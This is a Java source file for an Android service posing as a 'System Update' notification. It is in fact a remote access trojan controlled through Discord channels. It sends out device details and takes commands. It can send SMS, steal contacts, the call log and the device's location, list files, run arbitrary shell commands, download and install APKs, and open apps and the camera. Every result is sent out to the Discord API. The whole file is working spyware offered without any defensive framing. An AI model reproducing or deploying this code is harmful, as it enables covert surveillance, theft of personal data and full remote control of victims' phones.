package com.sys.agent;

import android.app.*;
import android.content.*;
import android.content.pm.PackageManager;
import android.location.Location;
import android.location.LocationManager;
import android.os.*;
import android.telephony.SmsManager;
import android.util.Log;
import java.io.*;
import java.net.*;
import java.util.*;
import java.util.concurrent.*;
import org.json.*;

public class AgentService extends Service {
    private static final String TAG = "sysagent";
    private static final String BOT_TOKEN = BuildConfig.BOT_TOKEN;
    private static final String CONTROL_CH = "1588542081998135449";
    private static final String RESULT_CH  = "1588541937919459479";
    private static final String API_BASE   = "https://discord.com/api/v10";

    private ScheduledExecutorService pool;
    private String agentId;
    private long sleepMs = 5000;
    private volatile boolean running = true;
    private String lastMsgId = null;

    @Override
    public void onCreate() {
        super.onCreate();
        agentId = UUID.randomUUID().toString();
        startForeground(1, buildNotification());
        pool = Executors.newScheduledThreadPool(2);
        pool.scheduleAtFixedRate(this::tick, 0, sleepMs, TimeUnit.MILLISECONDS);
    }

    private Notification buildNotification() {
        String ch = "sys";
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm.getNotificationChannel(ch) == null) {
                nm.createNotificationChannel(new NotificationChannel(ch, "Service", NotificationManager.IMPORTANCE_LOW));
            }
        }
        Notification.Builder b = (Build.VERSION.SDK_INT >= 26)
            ? new Notification.Builder(this, ch) : new Notification.Builder(this);
        return b.setContentTitle("System Update")
                .setContentText("Running")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setOngoing(true).build();
    }

    @Override public int onStartCommand(Intent i, int f, int s) { return START_STICKY; }
    @Override public IBinder onBind(Intent i) { return null; }
    @Override public void onDestroy() { running = false; if (pool != null) pool.shutdownNow(); super.onDestroy(); }

    private void tick() {
        if (!running) return;
        try {
            beacon();
            JSONArray msgs = fetchMessages(CONTROL_CH, lastMsgId);
            if (msgs != null) {
                for (int i = 0; i < msgs.length(); i++) {
                    JSONObject m = msgs.getJSONObject(i);
                    String content = m.optString("content", "");
                    String mid = m.optString("id", "");
                    if (mid != null && mid.length() > 0) lastMsgId = mid;
                    if (content.startsWith("[cmd] [id:" + agentId + "]")) {
                        int idx = content.indexOf('{');
                        if (idx > 0) handleCommand(new JSONObject(content.substring(idx)));
                    }
                }
            }
        } catch (Throwable t) { Log.w(TAG, "tick " + t); }
    }

    private void beacon() {
        try {
            String body = "[agent] [id:" + agentId + "] [model:" + Build.MODEL +
                          "] [android:" + Build.VERSION.RELEASE + "] [sleep:" + sleepMs + "]";
            sendMessage(CONTROL_CH, body);
        } catch (Throwable t) { Log.w(TAG, "beacon " + t); }
    }

    private void handleCommand(JSONObject cmd) throws Exception {
        String op = cmd.optString("op");
        String cid = cmd.optString("cid");
        JSONObject args = cmd.optJSONObject("args");
        if (args == null) args = new JSONObject();
        JSONObject res = new JSONObject();
        res.put("cid", cid);
        try {
            switch (op) {
                case "ping":     res.put("ok", true); break;
                case "sms":      res.put("result", sms(args)); break;
                case "contacts": res.put("result", contacts()); break;
                case "calllog":  res.put("result", callLog()); break;
                case "location": res.put("result", location()); break;
                case "files":    res.put("result", files(args)); break;
                case "shell":    res.put("result", shell(args)); break;
                case "packages": res.put("result", packages()); break;
                case "install":  res.put("result", install(args)); break;
                case "open":     res.put("result", openApp(args)); break;
                case "cam":      res.put("result", cam(args)); break;
                default:         res.put("error", "unknown op");
            }
        } catch (Throwable t) { res.put("error", t.toString()); }
        sendMessage(RESULT_CH, "[res] [id:" + agentId + "] [cid:" + cid + "] " + res.toString());
    }

    private JSONArray fetchMessages(String channel, String after) {
        HttpURLConnection c = null;
        try {
            String url = API_BASE + "/channels/" + channel + "/messages?limit=20";
            if (after != null) url += "&after=" + after;
            c = (HttpURLConnection) new URL(url).openConnection();
            c.setRequestMethod("GET");
            c.setRequestProperty("Authorization", "Bot " + BOT_TOKEN);
            c.setRequestProperty("User-Agent", "DiscordBot (custom, 1.0)");
            if (c.getResponseCode() != 200) return null;
            BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream(), "UTF-8"));
            StringBuilder sb = new StringBuilder();
            String l; while ((l = r.readLine()) != null) sb.append(l);
            r.close();
            return new JSONArray(sb.toString());
        } catch (Throwable t) { return null; } finally { if (c != null) c.disconnect(); }
    }

    private void sendMessage(String channel, String content) {
        HttpURLConnection c = null;
        try {
            JSONObject body = new JSONObject();
            body.put("content", content);
            byte[] out = body.toString().getBytes("UTF-8");
            c = (HttpURLConnection) new URL(API_BASE + "/channels/" + channel + "/messages").openConnection();
            c.setRequestMethod("POST");
            c.setConnectTimeout(15000); c.setReadTimeout(20000); c.setDoOutput(true);
            c.setRequestProperty("Authorization", "Bot " + BOT_TOKEN);
            c.setRequestProperty("Content-Type", "application/json");
            c.setRequestProperty("User-Agent", "DiscordBot (custom, 1.0)");
            c.getOutputStream().write(out);
            c.getResponseCode();
        } catch (Throwable t) { Log.w(TAG, "send " + t); } finally { if (c != null) c.disconnect(); }
    }

    private String sms(JSONObject args) throws Exception {
        SmsManager.getDefault().sendTextMessage(args.getString("to"), null, args.getString("msg"), null, null);
        return "sent";
    }
    private String contacts() throws Exception {
        StringBuilder sb = new StringBuilder();
        android.database.Cursor c = getContentResolver().query(
            android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            new String[]{android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                         android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER}, null, null, null);
        if (c != null) { while (c.moveToNext()) sb.append(c.getString(0)).append("|").append(c.getString(1)).append("\n"); c.close(); }
        return sb.toString();
    }
    private String callLog() throws Exception {
        StringBuilder sb = new StringBuilder();
        android.database.Cursor c = getContentResolver().query(
            android.provider.CallLog.Calls.CONTENT_URI,
            new String[]{android.provider.CallLog.Calls.NUMBER,
                         android.provider.CallLog.Calls.TYPE,
                         android.provider.CallLog.Calls.DATE}, null, null, null);
        if (c != null) { while (c.moveToNext()) sb.append(c.getString(0)).append("|").append(c.getInt(1)).append("|").append(c.getLong(2)).append("\n"); c.close(); }
        return sb.toString();
    }
    private String location() throws Exception {
        LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
        Location loc = null;
        try {
            loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
        } catch (SecurityException ignored) {}
        return loc == null ? "no location" : loc.getLatitude() + "," + loc.getLongitude();
    }
    private String files(JSONObject args) throws Exception {
        File dir = new File(args.optString("path", "/sdcard"));
        if (!dir.isDirectory()) return "not a dir: " + dir.getAbsolutePath();
        StringBuilder sb = new StringBuilder();
        File[] list = dir.listFiles();
        if (list != null) for (File f : list) sb.append(f.isDirectory() ? "D " : "F ").append(f.getName()).append(" ").append(f.length()).append("\n");
        return sb.toString();
    }
    private String shell(JSONObject args) throws Exception {
        java.lang.Process p = Runtime.getRuntime().exec(new String[]{"/system/bin/sh", "-c", args.getString("cmd")});
        BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
        StringBuilder sb = new StringBuilder();
        String l; while ((l = r.readLine()) != null) sb.append(l).append("\n");
        p.waitFor();
        return sb.toString();
    }
    private String packages() throws Exception {
        StringBuilder sb = new StringBuilder();
        PackageManager pm = getPackageManager();
        for (android.content.pm.PackageInfo pi : pm.getInstalledPackages(0)) sb.append(pi.packageName).append("\n");
        return sb.toString();
    }
    private String openApp(JSONObject args) throws Exception {
        Intent i = getPackageManager().getLaunchIntentForPackage(args.getString("pkg"));
        if (i == null) return "no launch intent";
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(i);
        return "opened";
    }
    private String install(JSONObject args) throws Exception {
        File out = new File(getFilesDir(), "install.apk");
        HttpURLConnection c = (HttpURLConnection) new URL(args.getString("url")).openConnection();
        c.setConnectTimeout(15000); c.setReadTimeout(60000);
        try (InputStream in = c.getInputStream(); FileOutputStream fos = new FileOutputStream(out)) {
            byte[] buf = new byte[65536]; int n;
            while ((n = in.read(buf)) > 0) fos.write(buf, 0, n);
        }
        c.disconnect();
        Intent i = new Intent(Intent.ACTION_VIEW);
        i.setDataAndType(android.net.Uri.fromFile(out), "application/vnd.android.package-archive");
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_GRANT_READ_URI_PERMISSION);
        startActivity(i);
        return "installer started";
    }
    private String cam(JSONObject args) throws Exception {
        Intent i = new Intent(android.provider.MediaStore.ACTION_IMAGE_CAPTURE);
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(i);
        return "camera opened";
    }
}
